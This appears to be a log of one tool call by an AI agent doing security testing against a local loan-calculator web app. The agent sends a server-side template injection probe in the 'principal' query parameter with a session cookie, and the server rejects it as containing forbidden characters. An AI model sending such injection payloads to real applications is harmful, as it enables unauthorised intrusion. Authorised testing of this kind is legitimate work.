# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-8
- **Identifier**: self_block_format_access
- **Call ID**: 3JDOKkswoWFCwHvfwSNLYhaw8uF

## Parameters

Parameter generation took **13.79s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "self_block_format_access",
  "params": {
    "url": "http://127.0.0.1:32848/total_loan_payments",
    "method": "GET",
    "query-params": "principal={%print('%(loan_principal)s' % self)%}&payment=1&term=1",
    "redirect-times": 0,
    "timeout": 10,
    "show-request": "no"
  },
  "call_expectations": "~5s; 400 not-a-number means self supports % format and block rendered (non-numeric output); 500 means KeyError (no such block) or TypeError (self not a mapping); 200 with numeric means block somehow renders to number (unlikely)"
}
```

<|TOOL_PARAM_headers_7xV8N|>
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI
<|TOOL_PARAM_headers_END_7xV8N|>
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%print('%(loan_principal)s' % self)%}&payment=1&term=1
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (350 bytes):
GET /total_loan_payments?principal=%7B%25print%28%27%25%28loan_principal%29s%27+%25+self%29%25%7D&payment=1&term=1 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 108ns, connect: 393.507µs, server: 4.46942ms, total: 5.341164ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 56)
[info] response packet [size:310] saved to /home/djx/yakit-projects/temp/http-response-2659279628.txt
[info] response packet (310 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 05:48:51 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 56

GET parameter `principal` contains forbidden characters.
``````````

## STDERR

(empty)
